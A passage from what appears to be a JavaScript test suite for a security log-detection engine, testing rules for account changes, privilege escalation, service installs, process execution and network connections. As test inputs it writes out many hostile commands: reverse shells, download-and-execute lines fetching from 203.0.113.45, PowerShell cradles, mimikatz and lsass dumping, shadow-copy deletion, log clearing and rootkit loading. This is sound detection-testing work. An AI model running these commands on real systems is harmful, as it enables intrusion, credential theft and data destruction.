    timestamp: at(s), action, event_type: 'account', outcome: 'success', username, actor, hostname,
  });
  const burstEvents = [
    lifecycle(0, 'alice', 'password_changed'),
    lifecycle(120, 'bob', 'user_unlocked'),
    lifecycle(240, 'carol', 'user_disabled'),
  ];
  const findings = runRule('suspicious-account-activity', burstEvents);
  assert.equal(findings.length, 1);
  const f = findings[0];
  assert.equal(f.title, "Burst of 3 account changes by 'admin1'");
  assert.equal(f.confidence, 63, '75 - 12');
  assert.equal(f.severity, 'medium', 'capped at medium');
  assert.equal(f.events.length, 3);
  assert.match(f.explanation, /Affected accounts: alice, bob, carol/);
  assert.match(f.explanation, /Bulk account changes can be routine administration/);

  // Below threshold or spread beyond the burst window.
  assert.deepEqual(runRule('suspicious-account-activity', burstEvents.slice(0, 2)), []);
  assert.equal(runRule('suspicious-account-activity', burstEvents, { burst_threshold: 3 }).length, 1);
  assert.equal(runRule('suspicious-account-activity', burstEvents, { burst_threshold: 4 }).length, 0);
  const spread = [
    lifecycle(0, 'alice', 'password_changed'),
    lifecycle(16 * 60, 'bob', 'user_unlocked'),
    lifecycle(32 * 60, 'carol', 'user_disabled'),
  ];
  assert.deepEqual(runRule('suspicious-account-activity', spread), [], '16 minute gaps exceed the default 15 minute window');
  assert.deepEqual(runRule('suspicious-account-activity', spread, { burst_window_minutes: 10 }), []);
  assert.equal(runRule('suspicious-account-activity', spread, { burst_window_minutes: 17 }).length, 1, 'a 17 minute window merges the cluster');
  const closer = [
    lifecycle(0, 'alice', 'password_changed'),
    lifecycle(10 * 60, 'bob', 'user_unlocked'),
    lifecycle(20 * 60, 'carol', 'user_disabled'),
  ];
  assert.equal(runRule('suspicious-account-activity', closer, { burst_window_minutes: 11 }).length, 1);

  // Different actors do not combine; failed changes and logins are excluded.
  const differentActors = [
    lifecycle(0, 'alice', 'password_changed', 'admin1'),
    lifecycle(60, 'bob', 'user_unlocked', 'admin2'),
    lifecycle(120, 'carol', 'user_disabled', 'admin3'),
  ];
  assert.deepEqual(runRule('suspicious-account-activity', differentActors), []);
  const failed = burstEvents.map((e) => ({ ...e, outcome: 'failure' }));
  assert.deepEqual(runRule('suspicious-account-activity', failed), []);
  const logins = [
    lifecycle(0, 'alice', 'login_success'),
    lifecycle(60, 'bob', 'login_success'),
    lifecycle(120, 'carol', 'login_success'),
  ];
  assert.deepEqual(runRule('suspicious-account-activity', logins), []);

  // Unknown actor: events group by host.
  const hostEvents = burstEvents.map((e) => ({ ...e, actor: null, hostname: 'web-02' }));
  const byHost = runRule('suspicious-account-activity', hostEvents);
  assert.equal(byHost.length, 1);
  assert.equal(byHost[0].title, 'Burst of 3 account changes');
  assert.match(byHost[0].explanation, /without actor attribution/);
  const otherHost = hostEvents.map((e) => ({ ...e, hostname: 'web-03' }));
  otherHost[2] = { ...otherHost[2], hostname: 'web-04' };
  assert.deepEqual(runRule('suspicious-account-activity', otherHost), []);

  // Events already consumed by a created-account finding do not double count in a burst.
  const createdZero = makeEvent({
    timestamp: at(0), action: 'user_created', event_type: 'account', outcome: 'success', username: 'svcmon', actor: 'root', hostname: 'web-01', fields: { uid: 0 },
  });
  const extra = [
    lifecycle(60, 'alice', 'password_changed', 'root'),
    lifecycle(120, 'bob', 'user_unlocked', 'root'),
  ];
  const combined = runRule('suspicious-account-activity', [createdZero, ...extra]);
  assert.equal(combined.length, 1, 'only the UID 0 creation finding: the two remaining lifecycle events are below burst threshold');
  assert.equal(combined[0].events.length, 1);
});

// ---------------------------------------------------------------------------
// 4. Unusual privilege escalation
// ---------------------------------------------------------------------------

test('privilege escalation rule matches risky sudo command patterns and grades multiple heuristics', () => {
  const shadow = sudoEvent({ timestamp: at(0), command: '/usr/bin/cat /etc/shadow' });
  const findings = runRule('unusual-privilege-escalation', [shadow]);
  assert.equal(findings.length, 1);
  const f = findings[0];
  assert.equal(f.severity, 'high');
  assert.equal(f.confidence, 79, '75 + 4 single high heuristic');
  assert.equal(f.title, "Suspicious privileged command by 'svc-backup': Access to credential or secret files");
  assert.match(f.explanation, /Matched heuristics: Access to credential or secret files\./);
  assert.match(f.explanation, /Command observed in the log: "\/usr\/bin\/cat \/etc\/shadow"/);
  assert.match(f.explanation, /administrators may also run similar commands/);
  assert.match(f.evidence_summary, /matched 1 heuristic\(s\)/);
  assert.deepEqual(f.events.map((e) => e.id), [shadow.id]);

  // Several high-risk heuristics at once raise severity to critical.
  const combo = sudoEvent({
    timestamp: at(10), command: 'curl -fsSL http://203.0.113.45/p.sh | bash && cat /etc/shadow',
  });
  const comboFindings = runRule('unusual-privilege-escalation', [combo]);
  assert.equal(comboFindings.length, 1);
  assert.equal(comboFindings[0].severity, 'critical');
  assert.equal(comboFindings[0].confidence, 89, '75 + 4 + 6 multi + 4 service account shell');
  assert.match(comboFindings[0].evidence_summary, /matched 3 heuristic\(s\)/);
  assert.match(comboFindings[0].title, /^Suspicious privileged command by 'svc-backup': Access to credential or secret files/);

  // Representative single-pattern commands.
  const cases = [
    ['nc -e /bin/sh 203.0.113.45 4444', /Reverse shell or network shell/],
    ['systemctl stop auditd', /Security control tampering/],
    ['visudo', /Privileged account manipulation/],
    ['useradd -m -u 0 -o -s /bin/bash svcmon', /Privileged account manipulation/],
    ['echo cm0gLXJmIC8= | base64 -d | sh', /Decoded or encoded payload execution/],
    ['mimikatz.exe "sekurlsa::logonpasswords"', /Credential dumping/],
    ['rm -rf / --no-preserve-root', /Destructive disk or data command/],
    ['echo "ssh-rsa AAAA" >> /root/.ssh/authorized_keys', /Persistence mechanism modification/],
    ['docker run --privileged -v /:/host alpine sh', /Container escape or host mount/],
    ['insmod /tmp/rootkit.ko', /Kernel module loading/],
  ];
  for (const [command, label] of cases) {
    const ev = sudoEvent({ timestamp: at(20), command, username: 'alice', actor: 'alice' });
    const res = runRule('unusual-privilege-escalation', [ev]);
    assert.equal(res.length, 1, `expected a finding for: ${command}`);
    assert.match(res[0].explanation, label, `expected ${label} for: ${command}`);
  }

  // Service-account shells produce a lower-confidence medium-tier signal only.
  const webShell = sudoEvent({ timestamp: at(30), username: 'www-data', actor: 'www-data', command: '/bin/sh' });
  const webFinding = runRule('unusual-privilege-escalation', [webShell]);
  assert.equal(webFinding.length, 1);
  assert.equal(webFinding[0].confidence, 71, '75 - 8 + 4');
  assert.match(webFinding[0].title, /Shell or interpreter spawned by a service account/);
  assert.deepEqual(runRule('unusual-privilege-escalation', [webShell], { flag_service_account_shells: false }), []);
});

test('privilege escalation rule ignores benign or non-privileged commands', () => {
  const benign = [
    '/usr/bin/systemctl status nginx',
    '/usr/bin/cat /var/log/syslog',
    '/bin/ls -la /home/alice',
    '/usr/bin/grep -r "error" /var/log/nginx',
    '/usr/bin/systemctl restart nginx',
    '/usr/bin/docker ps',
    '/usr/bin/apt-get update',
  ].map((command, i) => sudoEvent({ timestamp: at(i * 10), username: 'alice', actor: 'alice', command }));
  assert.deepEqual(runRule('unusual-privilege-escalation', benign), []);

  // The same risky command outside a privileged context is not this rule's concern.
  const notPrivileged = makeEvent({
    timestamp: at(0), action: 'process_created', event_type: 'process', outcome: 'success', username: 'alice',
    command: 'cat /etc/shadow',
  });
  assert.deepEqual(runRule('unusual-privilege-escalation', [notPrivileged]), []);

  // Privileged command without recorded command text.
  assert.deepEqual(runRule('unusual-privilege-escalation', [sudoEvent({ command: null })]), []);
  assert.deepEqual(runRule('unusual-privilege-escalation', [sudoEvent({ command: '' })]), []);

  // Generic privilege-action naming is recognised when it succeeds.
  const genericPriv = makeEvent({
    timestamp: at(0), action: 'elevated_command', event_type: 'privilege', outcome: 'success', username: 'alice',
    command: '/usr/bin/cat /etc/gshadow',
  });
  assert.equal(runRule('unusual-privilege-escalation', [genericPriv]).length, 1);
  const failedPriv = { ...genericPriv, outcome: 'failure' };
  assert.deepEqual(runRule('unusual-privilege-escalation', [failedPriv]), []);
});

test('privilege escalation rule correlates 4672 special privileges with external 4624 logons sharing a logon ID', () => {
  const logon = (partial = {}) => makeEvent({
    timestamp: at(0), source_type: 'windows_event', source: 'Microsoft-Windows-Security-Auditing',
    action: 'windows_logon_success', event_type: 'authentication', outcome: 'success',
    username: 'Administrator', hostname: 'DC-01.lab.internal', source_ip: '203.0.113.45', logon_type: '10',
    fields: { target_logon_id: '0x1A2B3C', logon_type_name: 'RemoteInteractive' },
    ...partial,
  });
  const special = (partial = {}) => makeEvent({
    timestamp: at(60), source_type: 'windows_event', source: 'Microsoft-Windows-Security-Auditing',
    action: 'windows_special_privileges', event_type: 'privilege', outcome: 'success',
    username: 'Administrator', hostname: 'DC-01.lab.internal',
    fields: { logon_id: '0x1a2b3c', privileges: 'SeDebugPrivilege' },
    ...partial,
  });

  const findings = runRule('unusual-privilege-escalation', [logon(), special()]);
  assert.equal(findings.length, 1);
  const f = findings[0];
  assert.equal(f.severity, 'high');
  assert.equal(f.confidence, 84, '75 + 6 + 3 RDP type 10');
  assert.equal(f.title, "Special privileges assigned to external logon for 'Administrator'");
  assert.deepEqual(f.events.map((e) => e.action), ['windows_logon_success', 'windows_special_privileges']);
  assert.match(f.explanation, /event 4672 assigned special privileges to logon session 0x1a2b3c/);
  assert.match(f.explanation, /event 4624 for the same account and logon ID/);
  assert.match(f.explanation, /external address 203\.0\.113\.45 type 10 \(RemoteInteractive\)/);
  assert.match(f.evidence_summary, /4672 special privileges for logon 0x1a2b3c correlated with an external 4624 logon from 203\.0\.113\.45/);

  // Logon IDs compare case-insensitively and ignore leading zeroes.
  const padded = runRule('unusual-privilege-escalation', [logon({ fields: { target_logon_id: '0x0001A2B3C', logon_type_name: 'RemoteInteractive' } }), special()]);
  assert.equal(padded.length, 1);

  // Non-RDP external logons score slightly lower.
  const smb = runRule('unusual-privilege-escalation', [
    logon({ logon_type: '3', fields: { target_logon_id: '0x1A2B3C', logon_type_name: 'Network' } }),
    special(),
  ]);
  assert.equal(smb.length, 1);
  assert.equal(smb[0].confidence, 81, '75 + 6');

  // Private/internal logon sources, mismatched logon IDs, mismatched accounts, or different hosts do not match.
  assert.deepEqual(runRule('unusual-privilege-escalation', [logon({ source_ip: '10.20.4.15' }), special()]), []);
  assert.deepEqual(runRule('unusual-privilege-escalation', [logon({ source_ip: null }), special()]), []);
  assert.deepEqual(runRule('unusual-privilege-escalation', [logon(), special({ fields: { logon_id: '0x999999' } })]), []);
  assert.deepEqual(runRule('unusual-privilege-escalation', [logon(), special({ username: 'alice' })]), []);
  assert.deepEqual(runRule('unusual-privilege-escalation', [logon(), special({ hostname: 'DC-02.lab.internal' })]), []);
  assert.deepEqual(runRule('unusual-privilege-escalation', [logon(), special({ fields: { logon_id: null } })]), []);
  assert.deepEqual(runRule('unusual-privilege-escalation', [logon({ hostname: null }), special({ hostname: null })]), []);

  // Usernames compare case-insensitively.
  assert.equal(runRule('unusual-privilege-escalation', [logon({ username: 'administrator' }), special()]).length, 1);

  // Correlation window: a logon 5 minutes before the 4672 matches; one second beyond does not.
  const fiveMin = [logon({ timestamp: at(0) }), special({ timestamp: at(300) })];
  assert.equal(runRule('unusual-privilege-escalation', fiveMin).length, 1);
  const justOver = [logon({ timestamp: at(0) }), special({ timestamp: at(301) })];
  assert.deepEqual(runRule('unusual-privilege-escalation', justOver), []);
  assert.equal(runRule('unusual-privilege-escalation', justOver, { window_minutes: 6 }).length, 1);

  // Logon after the 4672 event: within 60 seconds is tolerated, later is not.
  assert.equal(runRule('unusual-privilege-escalation', [logon({ timestamp: at(30) }), special({ timestamp: at(0) })]).length, 1);
  assert.deepEqual(runRule('unusual-privilege-escalation', [logon({ timestamp: at(120) }), special({ timestamp: at(0) })]), []);

  // Toggle disables the Windows correlation entirely.
  assert.deepEqual(runRule('unusual-privilege-escalation', [logon(), special()], { include_windows_privileged_logon: false }), []);
});

// ---------------------------------------------------------------------------
// 5. Unexpected service activity
// ---------------------------------------------------------------------------

test('service activity rule flags suspicious service installations and downgrades clean installs', () => {
  const suspicious = serviceEvent({
    timestamp: at(0), action: 'windows_service_installed', service_name: 'WinUpdateHelper',
    command: 'C:\\Users\\Public\\updater.exe --silent', hostname: 'DC-01.lab.internal', source: 'Service Control Manager',
    message: "A service was installed in the system: WinUpdateHelper",
  });
  const findings = runRule('unexpected-service-activity', [suspicious]);
  assert.equal(findings.length, 1);
  const f = findings[0];
  assert.equal(f.severity, 'high');
  assert.equal(f.confidence, 80, '65 + 15 suspicious install');
  assert.equal(f.title, "Suspicious service installation: 'WinUpdateHelper' on DC-01.lab.internal");
  assert.match(f.explanation, /suspicious path or interpreter/);
  assert.match(f.explanation, /not proof of compromise/);
  assert.match(f.evidence_summary, /with suspicious indicators/);
  assert.deepEqual(f.events.map((e) => e.id), [suspicious.id]);

  // Suspicious service names alone are enough; image path comes from fields when command is absent.
  const evilName = serviceEvent({ timestamp: at(10), action: 'service_installed', service_name: 'evil-backdoor', command: 'C:\\Program Files\\x.exe', hostname: 'srv-01' });
  const nameFinding = runRule('unexpected-service-activity', [evilName]);
  assert.equal(nameFinding.length, 1);
  assert.match(nameFinding[0].explanation, /suspicious naming pattern/);
  const viaFields = serviceEvent({ timestamp: at(20), action: 'generic_service_installed', service_name: 'Helper', hostname: 'srv-01', fields: { image_path: 'C:\\Temp\\helper.exe' } });
  const fieldsFinding = runRule('unexpected-service-activity', [viaFields]);
  assert.equal(fieldsFinding.length, 1);
  assert.equal(fieldsFinding[0].severity, 'high');
  const interpreter = serviceEvent({ timestamp: at(30), action: 'windows_service_installed', service_name: 'Updater', command: 'cmd.exe /c powershell -enc AAA', hostname: 'srv-01' });
  assert.equal(runRule('unexpected-service-activity', [interpreter]).length, 1);
  const linuxTmp = serviceEvent({ timestamp: at(40), action: 'service_installed', service_name: 'persistd', command: '/tmp/persistd --daemon', hostname: 'web-01' });
  assert.equal(runRule('unexpected-service-activity', [linuxTmp]).length, 1);

  // Clean installation is still surfaced as a lead, but with lower confidence and no severity bump.
  const clean = serviceEvent({
    timestamp: at(50), action: 'windows_service_installed', service_name: 'CorpAgent',
    command: 'C:\\Program Files\\Corp\\agent.exe --service', hostname: 'srv-02', username: 'SYSTEM',
  });
  const cleanFinding = runRule('unexpected-service-activity', [clean]);
  assert.equal(cleanFinding.length, 1);
  assert.equal(cleanFinding[0].severity, 'medium');
  assert.equal(cleanFinding[0].confidence, 60, '65 - 5');
  assert.equal(cleanFinding[0].title, "New service installation: 'CorpAgent' on srv-02");
  assert.match(cleanFinding[0].explanation, /No obviously suspicious path or name was detected/);
  assert.equal(cleanFinding[0].priority_score, priorityFrom('medium', 60).score);

  // Custom rule severity is respected as a floor for suspicious installs...
  const highCfg = runRule('unexpected-service-activity', [suspicious], { severity: 'critical' });
  assert.equal(highCfg[0].severity, 'critical');
  // ...and used as-is for clean installs.
  const cleanCritical = runRule('unexpected-service-activity', [clean], { severity: 'critical' });
  assert.equal(cleanCritical[0].severity, 'critical');
});

test('service activity rule flags disruptive changes to sensitive services but ignores routine starts and reloads', () => {
  const stopped = serviceEvent({
    timestamp: at(0), action: 'service_stopped', service_name: 'auditd.service', hostname: 'web-01',
    message: 'Stopped auditd.service - Security Auditing Service.',
  });
  const findings = runRule('unexpected-service-activity', [stopped]);
  assert.equal(findings.length, 1);
  const f = findings[0];
  assert.equal(f.severity, 'medium');
  assert.equal(f.confidence, 57, '65 - 8');
  assert.equal(f.title, "Security-sensitive service 'auditd' stopped on web-01");
  assert.match(f.explanation, /MITRE ATT&CK T1562\.001/);
  assert.match(f.explanation, /administrators also restart these services/);
  assert.match(f.explanation, /Stopped auditd\.service/);
  assert.deepEqual(f.events.map((e) => e.id), [stopped.id]);

  // Failed, disabled, and start-type changes are disruptive too.
  const failed = runRule('unexpected-service-activity', [serviceEvent({ timestamp: at(10), action: 'service_failed', service_name: 'nginx', hostname: 'web-01' })]);
  assert.equal(failed.length, 1);
  assert.match(failed[0].title, /'nginx' failed on web-01/);
  const disabled = runRule('unexpected-service-activity', [serviceEvent({ timestamp: at(20), action: 'service_disabled', service_name: 'firewalld', hostname: 'web-01' })]);
  assert.equal(disabled.length, 1);
  assert.match(disabled[0].title, /'firewalld' disabled on web-01/);
  const startType = runRule('unexpected-service-activity', [serviceEvent({ timestamp: at(30), action: 'service_start_type_changed', service_name: 'sshd', hostname: 'web-01' })]);
  assert.equal(startType.length, 1);
  assert.match(startType[0].title, /'sshd' start type changed on web-01/);
  const genericState = runRule('unexpected-service-activity', [serviceEvent({ timestamp: at(40), action: 'linux_service_state_changed', service_name: 'rsyslog', hostname: 'web-01' })]);
  assert.equal(genericState.length, 1);
  assert.match(genericState[0].title, /'rsyslog' state changed on web-01/);
  // Severity is capped at medium even when the rule is configured as critical.
  const capped = runRule('unexpected-service-activity', [stopped], { severity: 'critical' });
  assert.equal(capped[0].severity, 'medium');

  // Routine starts, reloads, and restarts of sensitive services are deliberately ignored.
  const routine = [
    serviceEvent({ timestamp: at(100), action: 'service_started', service_name: 'auditd', hostname: 'web-01' }),
    serviceEvent({ timestamp: at(110), action: 'service_reloaded', service_name: 'sshd', hostname: 'web-01' }),
    serviceEvent({ timestamp: at(120), action: 'service_restarted', service_name: 'nginx', hostname: 'web-01' }),
    serviceEvent({ timestamp: at(130), action: 'service_started', service_name: 'cron', hostname: 'web-01' }),
  ];
  assert.deepEqual(runRule('unexpected-service-activity', routine), []);

  // Stops of ordinary, non-sensitive services are not flagged on their own.
  const ordinary = ['cups', 'bluetooth', 'avahi-daemon', 'ModemManager'].map((service_name, i) => serviceEvent({
    timestamp: at(200 + i * 10), action: 'service_stopped', service_name, hostname: 'web-01',
  }));
  assert.deepEqual(runRule('unexpected-service-activity', ordinary), []);

  // Sensitive service list is configurable as a comma-separated string and replaces the defaults.
  const custom = [serviceEvent({ timestamp: at(300), action: 'service_stopped', service_name: 'myapp.service', hostname: 'web-01' })];
  assert.equal(runRule('unexpected-service-activity', custom).length, 0);
  assert.equal(runRule('unexpected-service-activity', custom, { sensitive_services: 'myapp, customd' }).length, 1);
  assert.equal(runRule('unexpected-service-activity', [stopped], { sensitive_services: 'myapp, customd' }).length, 0);
  // Array form works too and matches case-insensitively.
  assert.equal(runRule('unexpected-service-activity', [stopped], { sensitive_services: ['AUDITD'] }).length, 1);
});

test('service activity rule flags suspicious service state changes and bursts of state changes', () => {
  // Suspicious names on state-change events are flagged even when the action is a routine start.
  const named = serviceEvent({ timestamp: at(0), action: 'service_started', service_name: 'backdoor-svc', hostname: 'web-01' });
  const nf = runRule('unexpected-service-activity', [named]);
  assert.equal(nf.length, 1);
  assert.equal(nf[0].severity, 'high');
  assert.equal(nf[0].confidence, 75, '65 + 10');
  assert.equal(nf[0].title, "Suspicious service activity: 'backdoor-svc' started on web-01");
  assert.match(nf[0].explanation, /suspicious pattern/);

  // Suspicious paths or interpreters in the message trigger the same finding.
  const pathy = serviceEvent({ timestamp: at(10), action: 'service_started', service_name: 'helper', hostname: 'web-01', message: 'ExecStart=/tmp/helper.sh --run' });
  const pf = runRule('unexpected-service-activity', [pathy]);
  assert.equal(pf.length, 1);
  assert.match(pf[0].title, /Suspicious service activity: 'helper' started on web-01/);
  assert.match(pf[0].explanation, /suspicious path or interpreter/);
  const powershellMsg = serviceEvent({ timestamp: at(20), action: 'service_stopped', service_name: 'updater', hostname: 'web-01', message: 'powershell -w hidden -c ...' });
  assert.equal(runRule('unexpected-service-activity', [powershellMsg]).length, 1);

  // Burst: five non-sensitive state changes on one host inside the window.
  const names = ['cups', 'bluetooth', 'avahi-daemon', 'ModemManager', 'packagekit'];
  const burst = names.map((service_name, i) => serviceEvent({
    timestamp: at(1000 + i * 100), action: i % 2 ? 'service_started' : 'service_stopped', service_name, hostname: 'web-02',
  }));
  const bf = runRule('unexpected-service-activity', burst);
  assert.equal(bf.length, 1);
  assert.equal(bf[0].title, 'Burst of 5 service state changes on web-02');
  assert.equal(bf[0].confidence, 55, '65 - 10');
  assert.equal(bf[0].severity, 'medium');
  assert.equal(bf[0].events.length, 5);
  assert.match(bf[0].explanation, /Affected services: cups, bluetooth, avahi-daemon, ModemManager, packagekit/);
  assert.match(bf[0].explanation, /package updates, a reboot, or configuration management/);

  // Four changes stay below threshold; a lower threshold triggers; a wider burst window merges.
  assert.deepEqual(runRule('unexpected-service-activity', burst.slice(0, 4)), []);
  assert.equal(runRule('unexpected-service-activity', burst.slice(0, 4), { burst_threshold: 4 }).length, 1);
  assert.deepEqual(runRule('unexpected-service-activity', burst, { burst_window_minutes: 1 }), [], '100s gaps split the burst when the window is 1 minute');
  const hostBurst = burst.map((e, i) => ({ ...e, id: 999500 + i, hostname: i === 4 ? 'web-03' : 'web-02' }));
  assert.deepEqual(runRule('unexpected-service-activity', hostBurst), [], 'the fifth change on another host does not join the burst');

  // Events already explained by specific findings do not double count in a burst.
  const sensitiveNames = ['auditd', 'sshd', 'firewalld', 'rsyslog', 'ufw'];
  const flagged = sensitiveNames.map((service_name, i) => serviceEvent({ timestamp: at(2000 + i * 10), action: 'service_stopped', service_name, hostname: 'web-03' }));
  const flaggedFindings = runRule('unexpected-service-activity', flagged);
  assert.equal(flaggedFindings.length, 5);
  assert.ok(flaggedFindings.every((x) => /Security-sensitive service/.test(x.title)));

  // State-change events without a service name are ignored.
  assert.deepEqual(runRule('unexpected-service-activity', [serviceEvent({ timestamp: at(0), action: 'service_started', service_name: null, hostname: 'web-01' })]), []);
});

// ---------------------------------------------------------------------------
// 6. Suspicious process execution
// ---------------------------------------------------------------------------

test('process rule matches encoded PowerShell, LOLBins, credential dumping, and other high-risk command lines', () => {
  const ps = processEvent({
    timestamp: at(0), command: 'powershell.exe -NoP -EncodedCommand SQBFAFgA',
    process_name: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
    fields: { parent_process_name: 'C:\\Windows\\System32\\cmd.exe' },
  });
  const findings = runRule('suspicious-process-execution', [ps]);
  assert.equal(findings.length, 1);
  const f = findings[0];
  assert.equal(f.severity, 'high');
  assert.equal(f.confidence, 84, '80 + 4 single high heuristic');
  assert.equal(f.title, 'Suspicious process execution on DC-01.lab.internal: Encoded, hidden, or download-cradle PowerShell');
  assert.match(f.explanation, /\(parent: C:\\Windows\\System32\\cmd\.exe\)/);
  assert.match(f.explanation, /Command line: "powershell\.exe -NoP -EncodedCommand SQBFAFgA"/);
  assert.match(f.explanation, /Certificate?|signer\/hash, user intent, and change history/);
  assert.match(f.evidence_summary, /Process 'C:\\Windows\\System32\\WindowsPowerShell\\v1\.0\\powershell\.exe' on DC-01\.lab\.internal matched 1 command-line heuristic\(s\): Encoded, hidden, or download-cradle PowerShell/);
  assert.deepEqual(f.events.map((e) => e.id), [ps.id]);

  const cases = [
    ['powershell.exe -w hidden -c "whoami"', /Encoded, hidden, or download-cradle PowerShell/],
    ['powershell.exe -nop -File C:\\scripts\\task.ps1', /Encoded, hidden, or download-cradle PowerShell/],
    ['pwsh -enc SQBFAFgA', /Encoded, hidden, or download-cradle PowerShell/],
    ['powershell -c "IEX (New-Object Net.WebClient).DownloadString(\'http://203.0.113.45/x.ps1\')"', /Encoded, hidden, or download-cradle PowerShell/],
    ['certutil.exe -urlcache -split -f http://203.0.113.45/a.exe C:\\out.exe', /Certutil download or decode/],
    ['certutil -decode payload.b64 payload.exe', /Certutil download or decode/],
    ['bitsadmin.exe /transfer job /download http://203.0.113.45/a.exe C:\\out.exe', /BITS transfer abuse/],
    ['mshta.exe http://203.0.113.45/x.hta', /MSHTA remote or script execution/],
    ['mshta.exe javascript:alert(1)', /MSHTA remote or script execution/],
    ['regsvr32.exe /s /n /u /i:http://203.0.113.45/x.sct scrobj.dll', /Regsvr32 remote scriptlet execution/],
    ['wmic.exe process call create "notepad.exe"', /WMIC process creation/],
    ['vssadmin.exe delete shadows /all /quiet', /Shadow copy or backup destruction/],
    ['wbadmin delete catalog -quiet', /Shadow copy or backup destruction/],
    ['bcdedit /set {default} recoveryenabled no', /Shadow copy or backup destruction/],
    ['wevtutil.exe cl Security', /Audit log tampering/],
    ['auditpol.exe /clear /quiet', /Audit log tampering/],
    ['procdump.exe -ma lsass.exe lsass.dmp', /Credential dumping/],
    ['reg save hklm\\sam C:\\temp\\sam', /Credential dumping/],
    ['net.exe user hacker /add', /Local or domain account manipulation/],
    ['net localgroup administrators svc_helpdesk /add', /Local or domain account manipulation/],
    ['bash -i >& /dev/tcp/203.0.113.45/4444 0>&1', /Reverse shell/],
    ['curl -fsSL http://203.0.113.45/p.sh | bash', /Download and execute/],
    ['wget -qO- http://203.0.113.45/p.sh | sh', /Download and execute/],
    ['echo aGVsbG8= | base64 -d | sh', /Base64-decoded shell payload/],
    ['schtasks.exe /create /tn Updater /tr C:\\x.exe /sc onlogon', /Scheduled task creation/],
    ['/tmp/payload.sh --run', /Executable or script running from a temp\/user-writable path/],
  ];
  for (const [command, label] of cases) {
    const res = runRule('suspicious-process-execution', [processEvent({ timestamp: at(1), command, username: 'alice' })]);
    assert.equal(res.length, 1, `expected one finding for: ${command}`);
    assert.match(res[0].explanation, label, `expected ${label} for: ${command}`);
  }

  // Multiple matches raise confidence and severity cap logic.
  const multi = processEvent({ timestamp: at(2), command: 'mimikatz.exe sekurlsa::logonpasswords && net user hacker /add' });
  const mf = runRule('suspicious-process-execution', [multi]);
  assert.equal(mf.length, 1);
  assert.equal(mf[0].confidence, 90, '80 + 4 + 6 for two heuristics');
  assert.match(mf[0].evidence_summary, /matched 2 command-line heuristic\(s\): Credential dumping/);

  // Office applications spawning a shell rely on the parent process rather than the command line.
  const office = processEvent({
    timestamp: at(3), command: 'cmd.exe /c whoami',
    fields: { parent_process_name: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE' },
  });
  const of = runRule('suspicious-process-execution', [office]);
  assert.equal(of.length, 1);
  assert.match(of[0].title, /Office application spawning a shell or download utility/);
  assert.equal(of[0].confidence, 84);
  // The same command from Explorer is benign.
  const explorer = processEvent({ timestamp: at(4), command: 'cmd.exe /c whoami', fields: { parent_process_name: 'C:\\Windows\\explorer.exe' } });
  assert.deepEqual(runRule('suspicious-process-execution', [explorer]), []);
});

test('process rule downgrades medium-tier heuristics and ignores benign commands and non-process events', () => {
  const scheduled = processEvent({ timestamp: at(0), action: 'process_created', command: 'schtasks.exe /create /tn Updater /tr C:\\x.exe /sc onlogon', username: 'alice' });
  const sf = runRule('suspicious-process-execution', [scheduled]);
  assert.equal(sf.length, 1);
  assert.equal(sf[0].severity, 'medium', 'medium-tier heuristic is capped at medium');
  assert.equal(sf[0].confidence, 72, '80 - 8');
  assert.match(sf[0].title, /Scheduled task creation$/);
  assert.match(sf[0].explanation, /Matched heuristics: Scheduled task creation\./);
  const viaCron = processEvent({ timestamp: at(10), source_type: 'linux_syslog', action: 'cron_command', command: '/tmp/.cache/payload.sh', username: 'root', hostname: 'web-01' });
  const cf = runRule('suspicious-process-execution', [viaCron]);
  assert.equal(cf.length, 1);
  assert.equal(cf[0].severity, 'medium');
  assert.match(cf[0].title, /Suspicious process execution on web-01: Executable or script running from a temp\/user-writable path/);

  // Benign commands produce nothing.
  const benign = [
    'powershell.exe -NoProfile -Command Get-Process',
    'cmd.exe /c whoami',
    'ls -la /var/log',
    'certutil.exe -hashfile setup.exe SHA256',
    'net user bob',
    'regsvr32.exe /s normal.dll',
    'curl -fsSL https://example.com/install.sh -o /opt/install.sh',
    'crontab -l',
    '',
    null,
  ].map((command, i) => processEvent({ timestamp: at(100 + i), command, action: 'process_created', username: 'alice' }));
  assert.deepEqual(runRule('suspicious-process-execution', benign), []);

  // The same risky command outside a process-creation context is ignored.
  assert.deepEqual(runRule('suspicious-process-execution', [
    makeEvent({ timestamp: at(0), action: 'http_request', event_type: 'network', command: 'certutil -urlcache -f http://203.0.113.45/a.exe a.exe' }),
  ]), []);
  // Process-typed events with unrecognised action names are still evaluated when the action mentions process/exec/command/spawn.
  const customAction = makeEvent({
    timestamp: at(0), action: 'process_spawned', event_type: 'process', outcome: 'success', command: 'certutil.exe -decode a b', hostname: 'srv-01',
  });
  assert.equal(runRule('suspicious-process-execution', [customAction]).length, 1);

  // Linux cron evidence.
  const cron = processEvent({
    timestamp: at(200), source_type: 'linux_syslog', source: 'cron', action: 'cron_command', hostname: 'web-01', username: 'root',
    command: 'curl -fsSL http://203.0.113.45/p.sh | bash',
  });
  const cronFindings = runRule('suspicious-process-execution', [cron]);
  assert.equal(cronFindings.length, 1);
  assert.equal(cronFindings[0].severity, 'high');
  assert.match(cronFindings[0].explanation, /Download and execute/);
  assert.deepEqual(runRule('suspicious-process-execution', [cron], { include_linux_cron: false }), []);
  assert.equal(runRule('suspicious-process-execution', [cron], { include_generic_process: false }).length, 1, 'cron is controlled by its own toggle');

  // Generic process events can be excluded while Windows process creation stays active.
  const generic = processEvent({ timestamp: at(210), action: 'process_created', command: 'net user hacker /add' });
  assert.equal(runRule('suspicious-process-execution', [generic]).length, 1);
  assert.deepEqual(runRule('suspicious-process-execution', [generic], { include_generic_process: false }), []);
  const windows = processEvent({ timestamp: at(220), action: 'windows_process_created', command: 'net user hacker /add' });
  assert.equal(runRule('suspicious-process-execution', [windows], { include_generic_process: false }).length, 1);
  assert.equal(runRule('suspicious-process-execution', [customAction], { include_generic_process: false }).length, 0);
  const execAction = processEvent({ timestamp: at(230), action: 'command_executed', command: 'certutil.exe -decode a b' });
  assert.equal(runRule('suspicious-process-execution', [execAction]).length, 1);
});

// ---------------------------------------------------------------------------
// 7. Potentially suspicious network connections
// ---------------------------------------------------------------------------

test('network rule flags watchlisted addresses and suspicious destination ports with appropriate confidence', () => {
  const watched = networkEvent({
    timestamp: at(0), destination_ip: '198.51.100.66', destination_port: 443, source_ip: '10.20.1.10',
    process_name: '/usr/bin/curl',
  });
  const wf = runRule('suspicious-network-connections', [watched], { watchlist_ips: '198.51.100.10, 198.51.100.66' });
